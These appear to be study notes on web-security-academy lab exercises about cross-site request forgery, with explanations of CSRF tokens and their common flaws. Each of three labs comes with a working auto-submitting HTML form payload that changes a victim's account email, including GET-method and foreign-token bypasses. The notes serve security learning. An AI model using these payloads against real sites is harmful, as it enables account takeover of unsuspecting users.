## Lab: CSRF vulnerability with no defenses

**payload :**
```
<form action="https://0a610074040e72ed805899bf00bd007d.web-security-academy.net/my-account/change-email" method="POST">

<input type="hidden" name="email" value="s0vndfve@gmail.com">

</form>

<script>
document.forms[0].submit();
</script>

```

this last js part will make the victim browser to execute the above http request without any action from the user like clicking any submit
button or smtg.


csrf token - verifies the authenticity of requests made by a user. Each CSRF token is unique to an individual user session and is embedded in web forms or requests.it is made by the server and shared with client application.

common way to pass the csrf token with the http request :

```
<form name="change-email-form" action="/my-account/change-email" method="POST">
    <label>Email</label>
    <input required type="email" name="email" value="example@normal-website.com">
    <input required type="hidden" name="csrf" value="50FaWgdOhi9M9wyna8taR1k3ODOR8d6u">
    <button class='button' type='submit'> Update email </button>
</form>
```

Common flaws in CSRF token implementation 

## Lab: CSRF where token validation depends on request method

Simply use the GET method instead of traditional Post method for form submission.

```
<form action="https://0a4c006803fe87098279066f000700c4.web-security-academy.net/my-account/change-email" method="GET">

<input type="hidden" name="email" value="s0vndfvdvdfefdfve@gmail.com">

</form>

<script>
document.forms[0].submit();
</script>
```

## Lab: CSRF where token validation depends on token being present

simply pass the request without any csrf, it validates CSRF token if it is only present and if it is not present it will not check for token.


## Lab: CSRF token is not tied to the user session

server checks weather the csrf token is a valid csrf but not checks weather that token belong to the user that sent the request. 

here, the attacker will first login using his creds and gets his CSRF token and attaches that in the request to the victim.

payload ::
```
<form action="https://0ac200c003c684fe80a4803200dc0096.web-security-academy.net/my-account/change-email" method="POST">

<input type="hidden" name="email" value="vein@gmail.com">
<input type="hidden" name="csrf" value="oO2dJGr6Z1f257mIB6aYyoaaBTPvlisg">

</form>


<script>
document.forms[0].submit();
</script>
```
 
